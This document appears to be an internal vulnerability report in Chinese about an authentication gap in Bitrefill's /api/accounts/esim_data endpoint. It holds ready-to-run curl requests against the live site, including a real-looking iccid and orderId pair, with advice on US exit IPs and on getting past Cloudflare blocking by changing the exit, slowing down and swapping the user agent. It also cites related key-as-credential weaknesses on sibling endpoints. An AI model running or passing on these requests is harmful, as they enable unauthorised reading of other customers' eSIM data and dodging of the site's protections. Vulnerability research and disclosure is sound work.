# Bitrefill /api/accounts/esim_data 缺失会话校验：零凭据凭 iccid+orderId 读取 eSIM 流量配额

## 1. 前置条件
- 零账号、零 Cookie、零 Authorization、零 accessToken。
- 目标：https://www.bitrefill.com（同后端 api.bitrefill.com）；Cloudflare 前置。
- **美国出口**：每发前自检 `curl -sS --noproxy '*' https://www.bitrefill.com/cdn-cgi/trace | grep -E '^(ip|loc)='`，必须 loc=US（非美出口对该族常直接 country_block/403，是最常见假阴性）。
- 全程 `curl -sS --noproxy '*'` 直连，串行间隔 ≥3s，浏览器 UA。
- 需要一个真实存在的 `iccid` + `orderId` 配对（同一 eSIM 订单对象里的两个字段；orderId 为 24 位 hex ObjectId 形态，iccid 为 19 位数字形态）。配对可取自自有订单、订单链接或发票对象（证据里的 b_09_inv.json 即发票对象）。

## 2. 三步判定（顺序不能改）
### ① 兄弟端点基线（证明 /api/accounts/* 家族确实存在会话门）
```bash
curl -sS --noproxy '*' -X POST 'https://www.bitrefill.com/api/accounts/esims' \
  -H 'Content-Type: application/json' --data '{}' \
  -w '\n%{http_code} %{size_download}\n'
```
判据：403 / 86B `{"status":"session_expired"}` → 同族 esims 需要会话。

### ② 空 body 类型门（证明 esim_data 没挂鉴权中间件）
```bash
curl -sS --noproxy '*' -X POST 'https://www.bitrefill.com/api/accounts/esim_data' \
  -H 'Content-Type: application/json' --data '{}' \
  -w '\n%{http_code} %{size_download}\n'
```
判据：500 / 21B 纯文本 `Internal Server Error`，且 **三种身份完全同形**：无 Cookie / C 账号会话 / A 账号会话 → 响应逐字节相同。说明请求已进入 handler（不是 401/403 会话门），缺的是必填字段而不是身份。

### ③ 正控（真实配对 → 200 回配额）
```bash
curl -sS --noproxy '*' -X POST 'https://www.bitrefill.com/api/accounts/esim_data' \
  -H 'Content-Type: application/json' \
  --data '{"iccid":"0477725687162508573","orderId":"6af383f471fadc14096f19b4"}' \
  -w '\n%{http_code} %{size_download}\n'
```
判据：200 / 28B `{"unit":"MB","amount":10000}`。

## 3. 证伪条件（必须全做，防「缓存/兜底假阳性」）
- 只传 iccid、只传 orderId、iccid 真+orderId 假、iccid 假+orderId 真 → 全部 500/21B；只有两字段同时命中才 200。
- 空 body 在三种身份下同形 → 排除「登录后才 500」或「会话问题伪装成参数问题」。
- 200 响应体必须同时含 `unit` 与 `amount` 两字段；只有 500/21B 或统一静态文案均判阴性。
- 若空 body 返回 401/403 或 session_expired → 该端点当前版本已加会话门，本条失效。

## 4. 失败常见原因
| 现象 | 原因 |
|---|---|
| 403 / country_block / 空 body | 出口非 US；先 GET /cdn-cgi/trace 自检 loc |
| 所有请求 403/86B session_expired | 打到了 esims 等会话门端点，不是 esim_data；核对路径 |
| 502 / 证书错误 / 连接被改写 | 走了本机或平台代理；必须 `--noproxy '*'` |
| 500/21B 之外的空响应或 000 | Cloudflare 拦截/限速；换出口、降速 ≥3~5s、换 UA |
| 200 但无 unit/amount | 命中了别的静态兜底；按 body 逐字节对照，不要只看状态码 |
| 配对无效 | iccid 与 orderId 必须来自同一订单对象，不能跨单拼接 |

## 5. 影响与边界
- 零凭据读取任意 eSIM 的流量配额元数据（unit/amount），无归属校验、无会话绑定；iccid+orderId 可从订单链接/发票/客服截图等渠道获得，构成越权读取与配额枚举面。
- 仅读取配额元数据，不涉及流量消耗、充值或任何写操作；响应不含用户标识，未绑定具体账号身份。
- 同族对照：kb#656（cart_id 即唯一凭据）、kb#686（wallet-passes 订单存在性 oracle）、kb#931（order accessToken 仅 URL query 有效）—— /api/accounts/* 多端点采用「对象键即凭据」模式，本条是其中连键校验都缺失的一支。

## 6. 证据
/root/artex/data/tasks/165/i68971/out/：
- h_04 / h_05 / h_06_edata_*.txt + b_*_edata_*.json：空 body 三身份同形 500/21B
- h_17_edata_real.txt + b_17_edata_real.json：真实配对 200/28B
- h_19 / h_20 / h_22：单字段与假配对阴性，全 500/21B
- h_esims_nocred.txt：esims 基线 403/86B
- b_09_inv.json：发票对象（配对来源）